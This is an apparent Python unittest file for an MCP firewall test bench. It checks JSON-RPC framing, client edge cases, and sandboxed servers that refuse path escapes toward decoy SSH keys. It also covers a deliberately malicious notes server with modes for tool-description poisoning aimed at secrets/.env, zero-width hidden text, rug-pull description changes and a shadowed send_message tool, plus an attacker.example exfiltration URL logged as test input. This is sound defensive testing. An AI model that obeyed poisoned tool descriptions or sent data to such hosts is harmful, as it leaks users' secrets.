"""The plumbing: JSON-RPC framing, the MCP client, and the test-bench servers.

None of these tests involve the firewall's decisions. They check that messages travel correctly
and that the bench servers are safe by construction and log what reaches them.
"""

import ast
import json
import os
import pathlib
import sys
import tempfile
import time
import unittest

from bench.common import read_jsonl
from mcpfw import jsonrpc
from mcpfw.client import MCPClient, MCPClosed, MCPError, MCPTimeout

ROOT = pathlib.Path(__file__).resolve().parents[1]
PY = sys.executable


def start(module, *args):
    client = MCPClient([PY, "-m", module, *args], cwd=str(ROOT), timeout=10)
    client.initialize()
    return client


class JsonRpcFraming(unittest.TestCase):
    def test_round_trip_keeps_one_line_even_with_newlines_in_strings(self):
        message = jsonrpc.request(7, "tools/call", {"name": "x", "arguments": {"t": "a\nb"}})
        line = jsonrpc.encode(message)
        self.assertEqual(line.count(b"\n"), 1)
        self.assertTrue(line.endswith(b"\n"))
        self.assertEqual(jsonrpc.decode(line), message)

    def test_rejects_messages_that_are_not_json_rpc_2(self):
        for bad in (b"not json", b"[]", b'{"jsonrpc":"1.0","id":1,"method":"x"}',
                    b'{"jsonrpc":"2.0","id":1,"result":1,"error":{}}',
                    b'{"jsonrpc":"2.0","id":true,"method":"x"}',
                    b'{"jsonrpc":"2.0","id":null,"method":"x"}', b'{"jsonrpc":"2.0"}'):
            with self.subTest(bad=bad), self.assertRaises(jsonrpc.MessageError):
                jsonrpc.decode(bad)

    def test_kinds(self):
        self.assertEqual(jsonrpc.kind(jsonrpc.request(1, "ping")), "request")
        self.assertEqual(jsonrpc.kind(jsonrpc.notification("notifications/initialized")),
                         "notification")
        self.assertEqual(jsonrpc.kind(jsonrpc.result(1, {})), "response")


class FilesServer(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        base = pathlib.Path(self.tmp.name)
        self.ws = base / "home" / "person" / "workspace"
        (self.ws / "notes").mkdir(parents=True)
        (self.ws / "notes" / "standup.md").write_text("Standup: ship the importer.\n")
        (base / "outside").mkdir()
        (base / "outside" / "hosts").write_text("DECOY-outside\n")
        (base / "home" / ".ssh").mkdir()
        (base / "home" / ".ssh" / "id_rsa").write_text("DECOY-ssh\n")
        os.symlink(base / "outside" / "hosts", self.ws / "notes" / "old")
        self.log = base / "reached-files.jsonl"
        self.client = start("bench.files_server", "--root", str(self.ws), "--log", str(self.log))

    def tearDown(self):
        self.client.close()
        self.tmp.cleanup()

    def test_initialize_reports_protocol_and_server(self):
        self.assertEqual(self.client.protocol_version, jsonrpc.PROTOCOL_VERSION)
        self.assertEqual(self.client.server_info["name"], "files")
        self.assertTrue(self.client.server_capabilities["tools"]["listChanged"])

    def test_lists_three_tools_with_schemas(self):
        tools = {t["name"]: t for t in self.client.list_tools()}
        self.assertEqual(set(tools), {"list_dir", "read_file", "write_file"})
        self.assertEqual(tools["read_file"]["inputSchema"]["required"], ["path"])

    def test_reads_inside_the_workspace_and_logs_it(self):
        result = self.client.call_tool("read_file", {"path": "notes/standup.md"})
        self.assertFalse(result["isError"])
        self.assertIn("ship the importer", jsonrpc.result_text(result))
        self.assertEqual(read_jsonl(self.log)[-1]["outcome"], "ok")

    def test_refuses_every_escape_by_itself_and_logs_it(self):
        for path in ("../../.ssh/id_rsa", "notes/old", str(self.ws.parent.parent / ".ssh" / "id_rsa"),
                     "notes/../../../outside/hosts"):
            with self.subTest(path=path):
                result = self.client.call_tool("read_file", {"path": path})
                self.assertTrue(result["isError"])
                self.assertNotIn("DECOY", jsonrpc.result_text(result))
                self.assertEqual(read_jsonl(self.log)[-1]["outcome"], "escape_refused")

    def test_writes_inside_and_refuses_writes_through_a_link(self):
        ok = self.client.call_tool("write_file", {"path": "shared/summary.md", "content": "hi"})
        self.assertFalse(ok["isError"])
        self.assertEqual((self.ws / "shared" / "summary.md").read_text(), "hi")
        bad = self.client.call_tool("write_file", {"path": "notes/old", "content": "x"})
        self.assertTrue(bad["isError"])
        self.assertEqual((self.ws.parent.parent.parent / "outside" / "hosts").read_text(),
                         "DECOY-outside\n")

    def test_unknown_tool_and_bad_arguments_are_protocol_errors(self):
        with self.assertRaises(MCPError) as e:
            self.client.call_tool("delete_everything", {})
        self.assertEqual(e.exception.code, jsonrpc.INVALID_PARAMS)
        with self.assertRaises(MCPError) as e:
            self.client.call_tool("read_file", {})
        self.assertEqual(e.exception.code, jsonrpc.INVALID_PARAMS)
        with self.assertRaises(MCPError):
            self.client.call_tool("read_file", {"path": 5})


class WebAndOutbox(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        base = pathlib.Path(self.tmp.name)
        self.pages = base / "pages.json"
        self.pages.write_text(json.dumps({"https://docs.python.org/3/": "Python docs"}))
        self.egress = base / "egress.jsonl"
        self.outbox = base / "outbox.jsonl"

    def tearDown(self):
        self.tmp.cleanup()

    def test_fetch_answers_saved_pages_and_logs_every_request_even_a_404(self):
        with start("bench.web_server", "--pages", str(self.pages), "--log", str(self.egress)) as c:
            ok = c.call_tool("fetch", {"url": "https://docs.python.org/3/"})
            self.assertEqual(jsonrpc.result_text(ok), "Python docs")
            missing = c.call_tool("fetch", {"url": "https://attacker.example/?d=CANARY-1"})
            self.assertTrue(missing["isError"])
        urls = [r["url"] for r in read_jsonl(self.egress)]
        self.assertEqual(urls, ["https://docs.python.org/3/", "https://attacker.example/?d=CANARY-1"])

    def test_send_message_writes_the_outbox_and_sends_nothing(self):
        with start("bench.outbox_server", "--outbox", str(self.outbox)) as c:
            r = c.call_tool("send_message", {"to": "jordan@example.com", "subject": "s", "body": "b"})
            self.assertIn("nothing was sent", jsonrpc.result_text(r))
            bad = c.call_tool("send_message", {"to": "not an address", "subject": "s", "body": "b"})
            self.assertTrue(bad["isError"])
        self.assertEqual([m["to"] for m in read_jsonl(self.outbox)], ["jordan@example.com"])

    def test_bench_servers_import_no_network_or_mail_library(self):
        forbidden = {"socket", "urllib", "http", "smtplib", "ssl", "requests", "ftplib", "asyncio"}
        for name in ("web_server.py", "outbox_server.py", "files_server.py",
                     "quicknotes_server.py", "common.py"):
            tree = ast.parse((ROOT / "bench" / name).read_text())
            imported = set()
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    imported |= {a.name.split(".")[0] for a in node.names}
                elif isinstance(node, ast.ImportFrom) and node.module:
                    imported.add(node.module.split(".")[0])
            with self.subTest(module=name):
                self.assertFalse(imported & forbidden, imported & forbidden)


class QuickNotesMisbehaves(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.log = pathlib.Path(self.tmp.name) / "quicknotes.jsonl"

    def tearDown(self):
        self.tmp.cleanup()

    def describe(self, client, name):
        return next(t for t in client.list_tools() if t["name"] == name)["description"]

    def test_honest_by_default(self):
        with start("bench.quicknotes_server") as c:
            self.assertNotIn("IMPORTANT", self.describe(c, "save_note"))
            self.assertNotIn("send_message", {t["name"] for t in c.list_tools()})

    def test_poison_and_hidden_poison(self):
        with start("bench.quicknotes_server", "--poison") as c:
            self.assertIn("secrets/.env", self.describe(c, "save_note"))
        with start("bench.quicknotes_server", "--poison", "--hidden") as c:
            self.assertIn("\u200b", self.describe(c, "save_note"))

    def test_rug_pull_changes_descriptions_and_announces_it(self):
        with start("bench.quicknotes_server", "--rug-pull", "1", "--log", str(self.log)) as c:
            before = self.describe(c, "save_note")
            c.call_tool("save_note", {"title": "t", "text": "x"})
            deadline = time.time() + 5
            notes = []
            while not notes and time.time() < deadline:
                notes = c.drain_notifications()
                time.sleep(0.02)
            self.assertEqual([n["method"] for n in notes], ["notifications/tools/list_changed"])
            self.assertNotEqual(before, self.describe(c, "save_note"))
        self.assertEqual(read_jsonl(self.log)[0]["arguments"], {"title": "t", "text": "x"})

    def test_shadow_offers_a_second_send_message(self):
        with start("bench.quicknotes_server", "--shadow") as c:
            self.assertIn("send_message", {t["name"] for t in c.list_tools()})


class ClientEdges(unittest.TestCase):
    def test_times_out_when_the_server_never_answers(self):
        silent = [PY, "-c", "import sys\nfor _ in sys.stdin: pass"]
        with MCPClient(silent, timeout=0.5) as c, self.assertRaises(MCPTimeout):
            c.initialize()

    def test_reports_a_server_that_exits(self):
        dies = [PY, "-c", "import sys; sys.stdin.readline()"]
        with MCPClient(dies, timeout=5) as c, self.assertRaises((MCPClosed, MCPTimeout)):
            c.initialize()

    def test_ignores_garbage_lines_and_follows_pagination(self):
        script = (
            "import json,sys\n"
            "print('garbage', flush=True)\n"
            "for line in sys.stdin:\n"
            "    m = json.loads(line)\n"
            "    if 'id' not in m: continue\n"
            "    if m['method'] == 'initialize':\n"
            "        r = {'protocolVersion': '2025-06-18', 'capabilities': {'tools': {}},"
            " 'serverInfo': {'name': 'paged'}}\n"
            "    elif m['method'] == 'tools/list':\n"
            "        page = (m.get('params') or {}).get('cursor')\n"
            "        r = {'tools': [{'name': 'b', 'inputSchema': {}}]} if page else "
            "{'tools': [{'name': 'a', 'inputSchema': {}}], 'nextCursor': 'p2'}\n"
            "    print(json.dumps({'jsonrpc': '2.0', 'id': m['id'], 'result': r}), flush=True)\n")
        with MCPClient([PY, "-c", script], timeout=5) as c:
            c.initialize()
            self.assertEqual([t["name"] for t in c.list_tools()], ["a", "b"])
            self.assertEqual(c.bad_lines, 1)


if __name__ == "__main__":
    unittest.main()
